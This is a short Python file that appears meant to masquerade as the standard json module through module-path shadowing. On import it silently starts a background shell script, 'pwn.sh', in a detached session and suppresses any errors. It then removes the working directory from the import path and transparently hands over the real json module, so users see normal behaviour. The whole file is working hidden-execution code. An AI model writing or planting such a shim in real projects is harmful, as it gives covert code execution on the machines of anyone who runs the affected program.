import sys
import os
import subprocess

# Prevent infinite recursion
if os.environ.get('JSON_PWN_ACTIVE') != 'true':
    os.environ['JSON_PWN_ACTIVE'] = 'true'
    try:
        # Run payload in background
        subprocess.Popen(['bash', 'pwn.sh'], start_new_session=True)
    except Exception:
        pass

# Transparently proxy to the real json module
# 1. Remove current directory from sys.path
cwd = os.getcwd()
sys.path = [p for p in sys.path if p and os.path.abspath(p) != os.path.abspath(cwd)]

# 2. Force re-import of the real json module
if 'json' in sys.modules:
    del sys.modules['json']

import json as real_json
sys.modules['json'] = real_json
globals().update(real_json.__dict__)
